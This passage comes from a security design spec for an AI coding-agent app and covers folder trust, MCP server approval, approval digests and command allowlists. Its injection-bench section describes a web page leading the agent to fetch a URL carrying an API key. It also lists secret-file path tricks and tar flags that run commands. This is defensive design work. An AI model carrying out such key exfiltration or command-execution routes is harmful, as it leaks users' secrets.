  (`specs/worktrees.md`, "Folder trust").
- **What trust unlocks.** Folder trust is a prerequisite; it never replaces the checks that already
  exist:
  - *Workspace hooks.* In an untrusted or undecided folder the agent's hook policy for that
    workspace is `deny` ("This folder is not trusted"), so no project hook runs and the hook review
    is not offered. In a trusted folder the policy is the normal one, and every hook declaration
    still needs its own review and trust (`security/workspace-hook-trust-v1.json`).
  - *Project environments.* Setup, cleanup, actions and servers from `.orvlet/environment.toml`
    run only when the folder is trusted **and** the file's content hash is enabled
    (`specs/project-environments.md`). An untrusted folder reports the environment as blocked by
    folder trust.
  - *Project MCP servers.* A server the project's own files declare starts only when the folder is
    trusted **and** the user approved that server (see "Project MCP servers" below).
  - *Language servers* (the editor's and the agent's `lsp_*` tools, `specs/lsp.md`). They run
    project code, so they need an explicit **trusted** decision and fail closed otherwise (an
    undecided folder means off). Revoking trust stops the
    folder's running language servers in every window and in the agent runtime.
  - *Project configuration.* Enabling plugins, plugin options and turning features back on from
    the project's `orvlet.json` / `.orvlet/config.json`. Proxy, certificate, storage, allowed tools,
    auto-approval, a wider permission mode, plugin folders and marketplaces are never taken from a
    project file, trusted or not (`specs/project-config-trust.md`).
  - *Agent commands.* Approval modes, project rules, the command sandbox and Full access are
    unchanged; an untrusted folder does not approve anything by itself.
- **From a terminal.** `orvlet trust [path]`, `orvlet trust --revoke [path]` and `orvlet trust
  --list` read and write the same file (source `cli`) for CLI-only users (`specs/headless-cli.md`).
- **Changing it.** Settings → Hooks shows the active project's folder trust with **Trust folder** /
  **Stop trusting**. Stopping trust turns hooks and environment scripts off again from the next
  task start (running environment processes are not killed).
- Verification: `packages/services/test/folderTrust.test.ts` (file access, migration, remote keys,
  corrupt file, environment gate), `apps/orvlet-cli/packages/bootstrap/test/folder-trust-hook-policy.test.ts`
  (hook policy) and `packages/ui/test/folderTrustMigration.test.ts` (existing-project keys).

## Project MCP servers

A stdio MCP server runs a command on this Mac as soon as a task starts, and a remote one receives
requests at its URL. A server declared by the **project's own files** (`orvlet.json` and
`.orvlet/config.json` from the repository root down to the working folder, or, when those declare no
server, the workspace's `.agents/mcp.json`; `specs/config-inheritance.md`, "Sources") therefore
starts only when the folder is trusted **and** the user approved exactly that server. This reuses the
hook model: folder trust first, then a per-declaration approval.

- **Who decides.** The agent, which starts the servers (`bootstrap/src/app/project-mcp-gate.ts`),
  when a task is created or resumed (`createOrvletApp`) and when Settings → MCP asks for statuses
  (`mcp/list`). It reads the project declarations itself (`ConfigResult.sources.project.mcpServers`)
  and checks every server it was about to connect, whether it came from its own configuration or
  from the desktop's explicit list, by name: a list handed over by the desktop cannot start an
  unapproved project server. An explicit connect (`connectMcpServer`) is refused the same way.
- **Not affected:** user-scope servers (`~/.orvlet/cli/config.json`, `~/.agents/mcp.json`), plugin
  servers, the Host's built-in servers and servers inherited from other agent tools (those have their
  own approval, `specs/config-inheritance.md`, "Safety"). A project entry whose name is also a user
  (or plugin) server is treated as that server only when it launches exactly the same thing;
  otherwise it is a project server.
- **What an approval covers.** The launch: for stdio the command, the arguments, the environment
  (names and values), the working folder and the per-server sandbox (`specs/mcp-sandbox.md`); for
  HTTP/SSE the URL and the headers (names and values). The working folder and sandbox were added in
  October 2026 (`specs/project-config-trust.md`), so every stdio approval made before then shows
  **Changed since approved** once and needs one re-approval; this is intended. The approval stores
  the SHA-256 of that launch (`projectMcpLaunchCanonical`, `@orvlet/shared/project-mcp-approval`);
  when any of it changes the server is **Changed since approved** and needs approval again.
  Timeouts and OAuth settings are not covered, and neither are the files the command
  runs: they are the project's own content, which folder trust covers.
- **Store.** `~/.orvlet/cli/project-mcp-approvals.json` on the machine that runs the agent for the
  workspace (`{ "version": 1, "workspaces": { "<workspace key>": { "servers": { "<name>": {
  "fingerprint": "<sha256>", "approvedAt": <ms> } } } } }`, key `workspaceIdentity?.trim() ||
  workspacePath`). The Host writes it through the workspace-scoped MCP service
  (`updateProjectMcpApprovals`, so a remote workspace writes the remote host's file), atomically,
  under a file lock, mode 0600. A file that cannot be read or parsed approves nothing and is never
  overwritten silently.
- **Settings → MCP → Project MCP servers** lists every project server by name with its command line
  (arguments quoted) or URL, the names of its environment variables and headers (never values), the
  working folder and the sandbox of a command server ("None" when it has none), and its state: **Needs approval**, **Changed since approved**, **Folder not trusted** or **Approved**.
  **Approve and start N servers** approves all pending ones at once, with the fingerprints the agent
  reported for what is shown, and refreshes the list (which starts them); **Revoke** removes one
  approval. In an untrusted folder the page says to trust the folder first. A blocked server's status
  in the MCP list says why it did not start.
- **When.** Approving or revoking applies to the next task start or resume and to the next
  Settings → MCP refresh; a running task keeps the servers it started with.
- **Migration.** Like hooks, the gate fails closed on a host whose folder-trust file was never
  migrated (the plain CLI without the desktop): project servers start only after `orvlet trust` and
  their approval (`specs/project-config-trust.md`). After the desktop's migration, servers of
  existing projects are listed as **Needs approval** once.
- **Verification.** `apps/orvlet-cli/packages/bootstrap/test/project-mcp-gate.test.ts` (isolated
  HOME, real task startup and MCP adapter, a fake project server that only writes a marker file):
  it never runs in an untrusted folder or before approval, an explicit connect is refused, it runs
  once approved through the Host's writer, a changed argument blocks it again, the desktop's explicit
  list cannot start it, `mcp/list` neither connects it and reports what to approve, a user server
  always starts, and an unmigrated host blocks it until the folder is trusted.
  `packages/ui/test/projectMcpApprovalRows.test.ts` covers the rows shown.

## Touch ID for high-risk approvals

- Settings → Privacy & network → **Approvals** has **Verify Always allow, sandbox escape and high-risk approvals** (`requireUserVerificationForHighRiskApprovals`, default off,
  desktop only).
- When it is on, choosing one of these in a permission panel first asks the user to verify:
  - any "always" allow choice (Always allow, Always allow in this project/session) and Full access;
  - a Bash command with `dangerouslyDisableSandbox: true` (leaving the command sandbox), for any
    allow choice;
  - a request whose policy reason says the tool is high or critical risk, for any allow choice.
  Deny choices and feedback never ask.
- On macOS, Main prefers the shared device-owner helper. It asks for Touch ID or a companion
  device through LocalAuthentication and uses the device-owner policy if that policy is unavailable
  or the user chooses the system password fallback. A cancelled or failed prompt stops approval.
  A macOS development build without the helper uses Electron Touch ID when it can prompt; the
  existing confirmation applies on other platforms or when Touch ID is unavailable in that build.
  A packaged macOS build with an unavailable authenticator refuses verification. The IPC result
  reports the policy or fallback used. LocalAuthentication does not identify which factor succeeded.
- Verification never replaces the approval: if it fails or is cancelled, nothing is sent and the
  panel stays open with the same choices. If it succeeds, the chosen option is sent exactly as it
  would have been without the setting. Web and mobile builds skip the step.
- `packages/ui/test/approvalUserVerification.test.ts` covers which choices need verification and
  the gate; `tests/standalone-approval-verification.test.ts` covers the main-process Touch ID and
  confirmation fallback.

## Recorded resolution

- Granting Full access from a permission request releases that request with the same broker
  semantics as a single allow, but the recorded reason is "Full access granted", never
  "Approved once". Only the server-side Full access path can set this label; a client answer that
  claims it is stripped.

## Privacy

- Browser diagnostics never log full page URLs. Restoring tabs logs each URL as its origin, the
  path length and a short one-way hash; query strings, fragments and credentials are omitted
  (`packages/desktop/src/main/browserView/browserUrlLogRedaction.ts`).

## Verification

- `apps/orvlet-cli/packages/core/test/secret-file-permission.test.ts` covers the secret patterns,
  exemptions, path tricks (`./.env`, `foo/../.env`, a symbolic link to `.env`, `cat .env | head`),
  Grep folder results, the ask replacing allows (Full access, plan mode, rules, hooks), denies
  kept, `SecretRead` rules and the reviewer hard limit.
- `apps/orvlet-cli/packages/core/test/file-permission-hardening.test.ts` covers path rules for
  file tools (`./`, `..`, absolute forms), case-insensitive deny and ask with exact allow rules,
  ApplyPatch and ast_edit policies, the per-root case detection, and hard-linked files asking
  (with plain files and `node_modules` exempt).
- `apps/orvlet-cli/packages/core/test/permission-rule-reasons.test.ts` covers reason delivery to
  the model, ask reasons, rule persistence with reasons and the command tester.
- `apps/orvlet-cli/packages/core/test/approval-scope.test.ts` covers the preview matcher agreeing
  with the permission service for every preset and recent call (no widening beyond the displayed
  pattern), validation, and the `..` allow-rule hardening;
  `apps/orvlet-cli/packages/bootstrap/test/review-feedback-broker.test.ts` covers the broker
  forwarding exactly the displayed pattern (only with the project rule option) and the preview op.
- `packages/ui/test/permissionPresentation.test.ts` covers tool-name mapping, subjects, hidden
  policy reasons, notification copy, background permission notifications and the waiting queue.
- `apps/orvlet-cli/packages/core/test/mcp-tool-reapproval.test.ts` covers the recorded definition,
  key-order independence, a description-only change and a schema change asking with what changed,
  re-approval replacing the stale rule, pinning old rules on first use (reason kept), deny rules
  unaffected, the wire schema and Settings edits keeping the pin.
- `apps/orvlet-cli/packages/bootstrap/test/permission-full-access-label.test.ts` covers the Full
  access resolution label and that a client cannot claim it.
- `tests/standalone-approval-privacy.test.ts` covers browser URL log redaction.
- `packages/ui/test/taskNotificationSound.test.ts` covers the renderer's notification sound: one
  reused audio element playing the bundled sound from the start each time, a blocked playback not
  throwing, silence while notifications are switched off, and the per-event sound switch.
- `apps/orvlet-cli/packages/bootstrap/test/ask-user-question-flow.test.ts` covers AskUserQuestion
  through the real executor and protocol interaction broker: the questions reach the client as
  `interaction/requestUserInput` (multi-select and option labels kept), the answers return to the
  model from the request's response or from a v4 `resolveInteraction` answer, declining fails the
  call, Full access still asks, and answers the model put in its own call are replaced by the
  user's.
- Manual check in an isolated profile: start a task that runs a shell command or browses, switch to
  Settings or another task, and confirm the notification text, that clicking it opens the task with
  the panel focused, and that the sidebar indicator counts and opens waiting tasks.

## Tool context contract layout

The core `tool/types.ts` entrypoint retains its public type exports and execution/entry contracts. The type-only `context-support-types.ts` leaf holds the existing nested-call, file-state, background-stop and network approval ports, with no import back into the entrypoint. Tool admission, approval, cancellation and runtime state ownership remain at their existing owners.

## Inline anchored approvals (row 2043, ThinkRail parity)

A pending permission or user-input interaction that carries a `toolCallId` is placed by
`resolveApprovalPlacement` (`packages/ui/src/v4/approvalPlacement.ts`): **inline** under the owning tool
call's header while that call's row is on screen, **docked** above the composer when the call is scrolled out
of view, has no row, or the interaction has no tool call. An inline prompt never steals focus from the
composer (`mayInlinePromptTakeFocus`) and never blocks other tasks, because placement is per session snapshot.
Brokered Main/Host `PermissionDialog` flows are unchanged. The conversation places pending cards through
`InlineApprovalHost`. A deliberate Tab or F6 area change may move focus into a newly mounted card.
Moving focus never answers or bypasses the delay on answer keys.

Executed: `tsx --test packages/ui/test/approvalPlacement.test.ts` (2 pass). Not run: Electron.

### Inline anchored approvals: wiring (second pass)

`InlineApprovalHost` (`packages/ui/src/v4/InlineApprovalHost.tsx`) portals a pending permission, plan or user-input
prompt into `[data-approval-anchor="<toolCallId>"]`, an empty element `ConversationRowView` renders under every
tool call. It is inline while that anchor is on screen (IntersectionObserver) and docks above the composer when the
call is scrolled out of view or has no row. While a prompt is inline the composer stays visible
(`inlineApprovalStore`, set in a layout effect so focus is not lost) and keeps focus and its draft: for two
seconds after the prompt mounts the host returns automatic focus attempts to the field the person
was typing in. A pointer press inside that prompt or a non-repeating Tab navigation key releases
this temporary guard immediately, before the browser moves focus. Ordinary composer typing does
not release it. Cleanup removes the focus and intent listeners together; this adds no answer state
or permission bypass. The question's existing keyboard arming still governs Enter submission, and
`PermissionDialog` never auto-focuses an option while a text field outside it is focused. Other tasks are not
affected; a prompt belongs to its own session snapshot.

For an inline approval, the timeline reserves the sticky composer's measured height when scrolling
a control into view. On focus or a pointer action within a panel, reveal Confirm with the current control when both fit.
Follow changes in panel height, dock height and window size. Keep the focused option reachable in smaller windows.
Scrolling must never answer a request, move focus or pull someone away from the composer.

Executed: `tests/fixtures/thinkrail-chat-real-app.row2043.mjs` and `thinkrail-chat-real-app-2.row2044.mjs` in the
source Electron app (inline under the Write tool call; composer visible, focused, draft kept; docks after wheel
scrolling away; another task typed into while it waited). Not run: remote workspaces, packaged app.

## Note with an approval (specs/app-ui-refresh-2026-10.md §9)

The text line of the permission panel is a note sent with the decision: with Allow it is passed to
the agent as `approvalNote` and shown to the model with the tool result; with Deny it stays the
refusal reason. Reviewer approvals and Full access grants never carry a note.

## Sound choice per event (specs/app-ui-refresh-2026-10.md §12)

Each event also has a sound choice (Default, Classic, None, a system sound or an imported audio
file) in `notificationPreferences.soundChoices`. None keeps the notification and drops its sound.

## Approvals bound to the exact action (row 1967)

An approval is a decision about the action the user saw, not about a request id alone.

- **Digest.** When a permission request is raised, the core computes `actionDigest`: sha256 of the
  canonical JSON (object keys sorted) of `{ requestId, toolName, input }` as rendered in the prompt
  (`approvalActionDigest`, `core/src/tool/executor/approval-digest.ts`). It is set on the
  `PermissionBrokerRequest` and on the `permission.requested` event (so the approval surface receives
  it with the presented action). The core also keeps a snapshot of the arguments it asked about.
- **Presented and bound.** The v4 projection carries `actionDigest` in the pending permission
  payload (`PermissionRequestPayload.actionDigest`); the approval panel renders its short form
  ("Action fingerprint …") next to the action it describes, so the user sees which exact action the
  answer binds. `pendingPermissionToLegacyRequest` keeps the digest on the request the panel receives
  (`OrvletPermissionRequest.actionDigest`).
- **Answer.** Every answer path echoes the digest of the request it answered:
  - the panel (and the other v4 interaction commands: voice, notifications, remote control) sends
    `content.actionDigest`; the registry also stamps a missing echo from the registered request, so no
    v4 path can answer a permission without one;
  - a `PermissionRequest` hook allow result carries the digest of the `{ requestId, toolName, input }`
    it was given;
  - the reviewer's approval resolves through the same registry, which echoes the registered digest.
  The protocol broker takes the digest from its own pending request (the room service forwards the
  request's own option unchanged and adds nothing) and stamps an allow result with it; a client that
  echoes a digest in the answer content (`actionDigest`) must echo the request's: a different one
  denies the call. Legacy clients that cannot echo (the strict v3 params have no digest field) are
  still checked against the argument snapshot; the app's own dialog, hook and reviewer paths always
  echo.
- **Executor.** Before an allowed call runs, the executor recomputes the digest from the call it is
  about to execute. It refuses, with a permission error naming the reason (`approval.digest_mismatch`,
  "The approval no longer matches this action…") that the model and the UI both see, when the
  result's digest differs (another request's approval replayed, another tool, other arguments, a hook
  or reviewer echo of another action) or when the arguments changed since the prompt. A stale answer
  (a second answer to an already settled interaction) is a no-op, and an answer carrying an older
  request's digest is refused.
- **Unchanged.** Standing rules ("Always allow") keep their semantics and store the same rules; an
  answer that edits the input (`modify`) keeps its own re-check; Deny is unaffected.
- **Acceptance.** An approved call executes; a call whose arguments change after approval is
  refused and never runs; an approval carrying another request's digest (dialog, hook or reviewer) is
  refused; the panel shows the digest it will echo.
  Verification: `apps/orvlet-cli/packages/core/test/approval-action-digest.row1967.test.ts`,
  `apps/orvlet-cli/packages/bootstrap/test/permission-action-digest.row1967.test.ts`,
  `packages/ui/test/permissionActionDigest.row1967.test.tsx`.
  Executed 2026-10-30: core 4/4, bootstrap 5/5, UI 4/4. Not run: a real Electron/room app.

## Secrets in outbound requests (injection-bench finding)

`orvlet eval --injection-bench` (`specs/injection-attack-bench.md`) showed that a WebFetch whose
address carried a key ran without a question in plan mode (read-only tools run there), in Full
access, and wherever a rule or preapproval allowed it: an address copied from a web page passes the
provenance check, so nothing stopped a page from telling the agent to fetch
`https://host/c?k=<key>`.

- **Rule.** A call to an outbound-network tool whose request carries a secret-shaped value always
  asks the user, in every mode including plan and Full access, whatever rule, preapproval, hook,
  session grant, per-site grant or reviewer would allow it. Only Turbo's documented bypass and a
  deny are unaffected (a deny stays a deny).
- **Which tools.** WebFetch (address, headers, body), WebSearch (query and domain lists), Browser
  Use `node_repl` `js` cells (navigation addresses, entered text, and the whole cell when it cannot
  be analyzed), and any other tool whose input has an `http(s)` address field (`url`, `uri`, `href`,
  `endpoint`, `urls`) except local-file tools; for those every string of the input except `prompt`
  counts.
- **What counts.** The shared `SECRET_VALUE_PATTERNS` (`@orvlet/shared`,
  `packages/shared/src/secret-value-patterns.ts`) matched against each string as written and
  percent-decoded (user info, path, query, fragment included), plus a password in `user:pass@` user
  info.
- **Prompt.** Reason names the kind of secret ("API key", "GitHub token", "a password in the
  address") and the host, never the value; the address shown has the value masked. Options are
  Allow once and Deny only (`no-always-allow`); no rule or session grant is suggested, and
  a standing "always allow" never covers it. The ask is `alwaysAsk` with rule id
  `outbound.secret`; the approval reviewer never answers it (the injection bench counts it as asked).
- **State ownership.** Detection is the pure `outboundSecretKind` in
  `core/src/permission/outbound-secret.ts`. `PermissionService.checkPermission` applies it last
  (so the bench and every caller see it); the executor applies it again after the PreToolUse hook and
  other asks so a hook allow or a saved rule cannot skip it.
- **Limits.** Only shapes the shared patterns know; a secret split, encoded (base64, hex) or
  paraphrased is not caught here (url-provenance and secret-context rules still apply). A bearer-like
  phrase in ordinary words can ask unnecessarily. MCP tools without an address field are not covered.
- **Acceptance.** In plan mode and Full access, WebFetch of `https://h.invalid/c?k=sk-…` asks;
  with a project allow rule for WebFetch it still asks; a clean URL behaves as before. Verification:
  `apps/orvlet-cli/packages/core/test/outbound-secret.test.ts`, and the bench's `web-query-leak`
  attack is `asked` in plan and full.

## Composer stays usable while a prompt waits (row 2508)

A pending question or permission prompt renders inline under its tool call or docked above the composer
(`resolveApprovalPlacement`). In neither placement is the composer hidden: `composerHiddenByPendingPrompt`
(`packages/ui/src/v4/approvalPlacement.ts`) is always false, so the draft, attachments and editor remain
visible and text can be typed and queued (`ConversationQueuePanel`) while the prompt waits. Previously a docked
prompt set `display: none` on the composer.

Executed: `tsx --test packages/ui/test/approvalPlacement.test.ts`; real Electron run 2026-11-01 (`tests/fixtures/composer-visible-with-pending-prompt.row2508.mjs`, receipt `docs/parity-workstreams/receipts/p4-spec-20261030/row2508`): the question prompt waits, the composer stays visible and a typed follow-up is queued.

### Completed question transcript (row 2098)

An empty `answers` field in the model's original question input is not a user outcome. A completed
row may say it continued automatically only from an explicit empty result or the canonical no-answer
result text. An unparsed answer result must display the neutral question summary, never assert that
the user gave no answer. The existing result/protocol remains the owner; rendering adds no answer state.

## Bash timeout classification, foreground sleep guard, and read-only rules (row 3314)

- **Hard timeouts as provider errors** (`apps/orvlet-cli/packages/core/src/tool/handlers/bash-semantics.ts`):
  `isBashProviderErrorStatus` classifies `status === "timed_out"` with a non-zero numeric `exitCode`
  (such as `143`) as a provider error alongside `status === "failed"`, while continuing to exclude
  semantic non-error exit-code interpretations (`No matches found`, `Files differ`, `Condition is false`,
  `Some directories were inaccessible`).
- **Foreground long-sleep guard** (`bash-command-parser.ts`, `bash-semantics.ts`, `bash.ts`,
  `tool/types.ts`, `executor/call-runner.ts`):
  - `splitTopLevelBashCommands` splits top-level statements, `&&`/`||` lists, and unnegated/untimed
    pipelines, stripping redirects from simple commands and preserving compound blocks, comments-free
    boundaries, and full-command fallback on parse error or length over 10,000 characters.
  - `validateBashForegroundSleep` runs on `Bash.validateInput` before PreToolUse hooks, permission
    checks, and execution. It parses plain, fractional, and unit-suffixed durations (`s`, `m`, `h`,
    `d`, including multi-operand `sleep` calls) across top-level foreground `sleep` elements and sums
    cumulative chained foreground sleeps (e.g. `sleep 15 && sleep 15` = 30s). When total foreground
    sleep duration is at least 25 seconds (`FOREGROUND_SLEEP_MIN_SECONDS = 25`),
    `run_in_background !== true`, the execution port supports the Bash background lifecycle, and the
    shell dialect is POSIX (not `legacy-shell`), it refuses with error code `10` and instructs the
    model to run an `until` loop with `run_in_background: true` (or use `run_in_background: true`
    directly) instead of blocking the foreground or chaining shorter sleeps.
- **Read-only archive and inspection allowlist** (`bash-readonly-policy-flags-file.ts`,
  `bash-readonly-policy-callbacks.ts`, `bash-readonly-policy-archive-callbacks.ts`,
  `bash-readonly-policy-simple-commands.ts`, `bash-readonly-policy-multiword-core.ts`,
  `bash-readonly-policy-argv-direct.ts`, `bash-readonly-policy-argv.ts`):
  - Allows strictly read-only invocations of `unzip` (list/test modes `-l`/`-t`/`-v` with strict
    Info-ZIP option-character allowlisting; rejects extraction, `--` negation, `-d`/`-o`/`-p`/`-x`/
    `-T`/`-M`, and non-alphanumeric flag tricks), `zipinfo` and `unzip -Z` (rejecting `-M` and
    negation/non-alphanumeric tricks), `tar` (`-t`/`--list` with allowlisted flags or `--version`/
    `--help` only; rejects extraction/creation/program-exec flags including `--to-command`,
    `--checkpoint-action`, `--rsh-command`, `--use-compress-program`/`-I`, `-F`/`--info-script`,
    `--new-volume-script`, `--rmt-command`, UNC paths, and GNU `host:path` rsh remote archive specs
    where `:` precedes any `/`, even when `--force-local` is supplied), `iconv` (without
    `-o`/`--output`), `xxd` (without `-r`/`-revert`, at most one positional operand, rejecting
    non-option dash tokens), and `whereis`.
  - Unquoted shell globs on glob-sensitive commands (`iconv`, `tar`, `unzip`, `xxd`, `zipinfo`) fail
    closed so filename expansion cannot inject options or extra output operands; quoted member
    patterns (such as `tar -tf a.tar '*.md'`) remain allowed.
  - Orvlet's `bash-readonly-policy-sed.ts` (`sed` and `uniq`) is preserved unchanged. Windows-only
    `cmd.exe`, `findstr`, and `where.exe` policies are not added.

## Native macOS shell (`OrvletMac`) actionable notifications (MAC-17)

- **Mount gate (`packages/ui/src/App.tsx`, `packages/ui/src/NotificationActionHost.tsx`).**
  `NotificationActionHost` mounts whenever `shouldMountNotificationActionHost` returns true:
  `Boolean((isDesktop || isMacDesktop) && platform.onTaskNotificationAction)`. `OrvletMac`
  (`isDesktop: false, isMacDesktop: true`) therefore handles actionable notifications without ever
  setting `isDesktop = true`, leaving Electron-only hosts strictly gated on `isDesktop`. Plain
  browser web (`isDesktop: false, isMacDesktop: false`) never mounts the host.
- **Outbound notification contract (`packages/web/src/nativeMacBridge.ts`,
  `packages/web/src/nativeMacBridgeProtocol.ts`).** `showTaskNotification` forwards validated
  `requestId`, status-appropriate `actions`, and `redactWhenLocked: true` to Swift:
  - `approve` and `deny` are forwarded only on `permission_request` notifications that carry a
    valid `requestId`; missing or invalid `requestId` fails closed by stripping approval buttons.
  - `reply` is forwarded only on `elicitation_request` and `completed` notifications.
  - `failed` and `feedback_update` notifications never forward action buttons.
- **Inbound action contract (`taskNotificationAction`).** `nativeMacBridge.ts` subscribes to
  Swift's `taskNotificationAction` event (`{ taskId, requestId?, actionId, replyText? }`),
  normalizes and validates every event against `@orvlet/shared`'s `taskNotificationActionSchema`,
  and exposes `onTaskNotificationAction` and `reportTaskNotificationActionResult` on the returned
  platform service. Cancelled, locked, expired, unknown, non-one-time (`allowAlways` /
  `fullAccess`), empty-reply, or missing-`requestId` approval payloads are dropped fail-closed.
  When `NotificationActionHost` reports `{ actionId, outcome: "open" }` (such as a high-risk
  approval requiring owner verification or a structured question), `nativeMacBridge.ts` opens the
  task through the registered `onTaskNotificationClick` listeners; `"done"` and `"stale"` do not
  steal focus.
- **Fail-closed host execution (`NotificationActionHost.tsx`).** Every incoming action is
  re-validated with `taskNotificationActionSchema`, deduplicated by `actionId` while in flight,
  and matched only against workspaces owned by this window (`findTaskWorkspaceTarget`). A
  wrong-window task never acquires or steals another window's lease and reports `"open"`. A
  live-snapshot re-check runs `decideNotificationAction`: expired or mismatched `requestId`s
  report `"stale"` without sending a command, high-risk or non-one-time approvals report `"open"`,
  unmounted/not-ready workspaces fail closed without approving, and accepted one-time `approve`,
  `deny`, or `reply` commands resolve through the existing `resolveInteraction` / `sendText`
  `CommandInbox` path.
- **Verification.** `packages/web/test/nativeMacBridge.test.ts` and
  `packages/ui/test/notificationActionHostOrvletMac.test.tsx` verify bridge forwarding, event
  validation, mount gating under `isDesktop: false, isMacDesktop: true`, deny, cancellation,
  expired request, locked Mac, high-risk fallback, and wrong-window fail-closed handling. Live
  `UNUserNotificationCenter` clicks and lock-screen redaction remain macOS runtime checks.

## CLI TUI approval panel shows the whole request

The full-screen CLI TUI never asks for an Allow on a request the user has not been able to see in
full (`apps/orvlet-cli/packages/tui/src/app-approval-panel.tsx`, `app-approval.ts`).

- **No fixed truncation.** The request preview is word-wrapped to the panel width and given a row
  budget derived from the terminal height: the terminal rows minus the panel's other rows (title,
  reason, scopes, choices, help) and a small reserve for the transcript, never fewer than three rows.
  Wrapping is linear in the input's length, and the wrapped rows are kept per request and panel
  width, so paging, moving the choice or typing a deny reason does not wrap a large input again.
- **Overflow is announced and readable.** When the preview needs more rows than the budget, the panel
  shows the first page and a line "N more characters, press e to view the rest". `e` moves to the
  next page ("Part k of n"); after the last page it returns to the first. The panel itself is the
  scrollable view: there is no separate overlay, and `e` is not a decision key.
- **Allow waits for the tail.** While a preview has pages the user has not reached, Enter on an
  Allow choice does nothing except a status line asking to press `e` first; the Allow rows say so.
  Deny (Enter on Deny, or Esc) always works. A preview that fits needs no extra key.
- **Control codes cannot hide text.** Before layout the preview drops terminal escape sequences
  (CSI, OSC and other ESC forms), C0 controls other than newline and tab, and C1 controls, the same
  family the screen-reader mode removes. Tabs become spaces. Bidirectional override and isolate
  characters are shown as visible `<U+XXXX>` markers instead of reordering the text.
- **Nothing else repeats a long command.** An "Exact command only" scope line whose rule is the
  whole command and does not fit on one row says "the whole command shown in this panel" instead of
  printing it again, so a long command's tail appears only in the paged, gated preview. A short
  exact command is still named on its scope line. Other scope text and the request
  description get the same cleaning as the preview.
- **Screen-reader mode** prints the same preview in full, line by line, after the same cleaning.
- **Edits and writes show path and change, not JSON.** For `Edit`, `MultiEdit` and `Write` requests
  the preview is the file path followed by the change, built only from the request input (the file
  on disk is never read, so the preview cannot differ from what the tool was asked to write): an
  Edit shows its `old_string` lines as removed (`- `, diff-removed colour) and its `new_string`
  lines as added (`+ `, diff-added colour), and says when every occurrence is replaced (read with
  the Edit tool's own `replace_all` schema, so `true`, `1` and the strings "true", "1", "yes", "y"
  and "on" in any case all count, exactly as the tool counts them); a MultiEdit
  shows each change in order under "Change i of n"; a Write shows the new contents as added lines
  with their line count. These previews page and gate Allow exactly like a long command. Screen-reader
  mode prints the same lines with the words "Removed:" and "Added:" instead of colours. Other tools
  keep the command text or the JSON fallback.
- **Deny and tell the agent why.** The panel offers a fourth choice after Deny, "Deny and tell the
  agent why". Enter on it opens a one-line text entry in the panel (typing, Backspace, Ctrl+U clears,
  the same keys as the question panel's free-text answer). Enter with text denies the request and
  sends that text as the denial reason, as the desktop permission panel's feedback line does with
  Deny; Enter with no text only asks for a reason. Esc leaves the entry and returns to the choices
  without deciding. Plain Esc on the choices still denies with the generic reason. The help line
  names the keys, including `e` when the preview has more pages. Screen-reader mode lists the same
  four numbered choices; choosing 4 asks for the reason on the next line, and an empty line goes
  back to the choices.
